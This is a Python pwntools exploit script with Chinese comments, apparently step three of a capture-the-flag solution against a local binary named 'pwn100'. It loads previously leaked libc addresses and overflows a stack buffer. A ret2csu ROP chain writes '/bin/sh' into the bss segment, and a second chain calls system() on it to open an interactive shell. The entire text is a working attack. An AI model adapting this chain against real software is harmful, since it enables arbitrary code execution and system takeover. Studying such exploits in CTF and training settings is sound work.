from pwn import *
from time import sleep
context.arch = 'amd64'
context.log_level = 'info'
print('='*60); print('步骤3：system(bss) 拿 shell'); print('='*60)
puts_addr,libc_base,system_addr = [int(x,16) for x in open('pwn100_libc.txt').read().split()]
print('复用步骤1地址：libc_base=%s system=%s' % (hex(libc_base),hex(system_addr)))
p = process('./pwn100', aslr=False)
csu_pop=0x40075a; csu_call=0x400740; read_got=0x601028
pop_rdi=0x400763; ret=0x400764; main=0x4006b8; bss=0x601060; OFF=0x48
def csu(rbx,rbp,r12,r13,r14,r15,last):
    c = p64(csu_pop)
    c += p64(rbx)+p64(rbp)+p64(r12)+p64(r13)+p64(r14)+p64(r15)
    c += p64(csu_call)+b'\x00'*0x38+p64(last)
    return c
payload2 = b'A'*OFF + csu(0,1,read_got,8,bss,0,main)
payload2 = payload2.ljust(0xc8,b'\x00')
p.send(payload2); p.recvuntil(b'bye~\n'); p.send(b'/bin/sh\x00'); sleep(0.2)
print('/bin/sh 已重新写入 bss')
payload3 = b'A'*OFF + p64(ret)+p64(pop_rdi)+p64(bss)+p64(system_addr)
payload3 = payload3.ljust(0xc8,b'\x00')
p.send(payload3)
p.interactive()
